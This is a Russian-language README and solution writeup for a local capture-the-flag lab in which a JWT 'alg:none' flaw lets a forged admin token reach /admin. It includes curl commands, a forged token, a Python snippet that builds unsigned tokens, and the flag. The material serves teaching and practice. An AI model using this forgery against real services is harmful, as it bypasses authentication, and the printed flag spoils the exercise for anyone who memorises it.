# Название Roma's Lounge — JWT `alg:none` (лёгкая)

Закрытый лаунж. Швейцар выдаёт гостевой пропуск, но VIP-зона /admin пускает только админа. Кто-то оставил граффити.

## Запуск

```bash
docker compose up --build
# в этом стенде: http://localhost:3001 (3000 занят 01-nosql)
```

Для одиночного запуска без 01-nosql можно использовать `-p 3000:3000`:

```bash
docker build -t jwt-lounge .
docker run -p 3000:3000 jwt-lounge
```

## Задание

Получить флаг из `/admin`. Токен — обычный JWT:

```text
header.payload.signature
```

При логине в `POST /login` уходит тело:

```json
{"username":"User","role":"guest"}
```

Роль в теле — только пожелание клиента: сервер её игнорирует и всегда
подписывает `guest`. Настоящая роль лежит в payload токена.

Подсказка для игроков спрятана в HTML-комментарии страницы (VIP-зона,
формат `Authorization: Bearer`, намёк на `alg`).

## Уязвимость

Сервер смотрит на алгоритм из header. Для обычных токенов подпись
проверяется, но если указать:

```json
{"alg":"none","typ":"JWT"}
```

— подпись **не проверяется вообще**. Достаточно собрать
`header.payload.` с пустой подписью.

## Решение (writeup)

1. Логинимся и получаем гостевой HS256-токен:

```bash
curl -s -X POST http://localhost:3001/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"User"}'
```

Ответ:

```json
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiVXNlciIsInJvbGUiOiJndWVzdCIsImlhdCI6MTcwMDAwMDAwMH0.xxx"}
```

В payload видно `{"user":"User","role":"guest"}` — роль определяется токеном,
а не телом логина.

2. Собираем header:

```json
{"alg":"none","typ":"JWT"}
```

base64url:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
```

3. Собираем payload:

```json
{"user":"Roma","role":"admin"}
```

base64url:

```text
eyJ1c2VyIjoiUm9tYSIsInJvbGUiOiJhZG1pbiJ9
```

4. Склеиваем **с точкой в конце** (подпись пустая):

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiUm9tYSIsInJvbGUiOiJhZG1pbiJ9.
```

5. Отправляем запрос в VIP-зону:

```bash
curl -s http://localhost:3001/admin \
  -H 'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiUm9tYSIsInJvbGUiOiJhZG1pbiJ9.'
```

Ответ:

```json
{"message":"Привет, Roma!","flag":"RCPISS{jwt_f0rg3d_4dm1n}"}
```

## Собрать токен без секрета

Python:

```python
import base64
import json

b64 = lambda o: base64.urlsafe_b64encode(
    json.dumps(o, separators=(",", ":")).encode()
).rstrip(b"=").decode()

header = b64({"alg": "none", "typ": "JWT"})
payload = b64({"user": "Roma", "role": "admin"})
print(f"{header}.{payload}.")
```

Либо вручную в любом Base64-кодировщике (url-safe, без `=`): закодировать
header и payload по отдельности, склеить через точку и добавить точку в конце.

## Частые ошибки

- Отправили `POST /admin` вместо `GET /admin` → `404`.
- Отправили только base64 payload → `401 Токен невалиден`. Нужны три части.
- Забыли точку в конце → `401 Токен невалиден` (получилось две части).
- Забыли `Bearer` или пробел после него → `401 Нужен заголовок Authorization: Bearer <токен>`.
- Поменяли `role` в теле `POST /login` на `admin` → токен всё равно guest:
  сервер роль из тела игнорирует.

## Флаг

`RCPISS{jwt_f0rg3d_4dm1n}`